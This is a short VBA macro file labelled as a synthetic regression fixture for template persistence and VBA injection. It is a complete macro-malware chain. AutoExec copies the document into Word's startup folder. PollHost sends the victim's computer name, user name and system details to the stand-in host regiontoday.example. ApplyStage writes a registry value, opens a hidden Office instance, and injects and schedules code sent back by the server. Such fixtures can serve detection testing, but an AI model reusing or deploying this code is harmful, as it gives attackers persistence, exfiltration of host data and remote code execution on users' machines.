Rem Minimal synthetic regression fixture for AutoExec template persistence and dynamic VBA injection.
Sub AutoExec()
    ActiveDocument.SaveAs2 FileName:=Application.StartupPath & "\tmpl.dotm", FileFormat:=15, AddToRecentFiles:=False
    Application.OnTime Now + TimeValue("00:00:03"), "PollHost"
End Sub

Sub PollHost()
    Set http = CreateObject("MSXML2.ServerXMLHTTP")
    http.Open "GET", "https://regiontoday.example/rss", True
    http.setRequestHeader "hardwareid", Environ("COMPUTERNAME")
    http.setRequestHeader "userid", Environ("USERNAME")
    http.setRequestHeader "display", System.HorizontalResolution & "x" & System.VerticalResolution
    http.setRequestHeader "locale", System.LanguageDesignation
    http.setRequestHeader "ver", System.Version
    http.setRequestHeader "proc", Environ("NUMBER_OF_PROCESSORS")
    http.Send
    If Mid(http.responseText, 1, 4) = "@--@" Then
        ApplyStage Mid(http.responseText, 5, Len(http.responseText))
    End If
End Sub

Sub ApplyStage(raw)
    Dim parts() As String, app As Object, doc As Object
    parts = Split(raw, "###")
    CreateObject(parts(0)).RegWrite Replace(parts(1), "VERSION", Application.Version), 1, parts(2)
    Set app = CreateObject(parts(3))
    app.Visible = 0
    Set doc = app.Documents.Add
    doc.VBProject.VBComponents(parts(4)).CodeModule.AddFromString parts(5)
    app.OnTime Now + TimeValue("00:00:1"), "RunStage"
End Sub
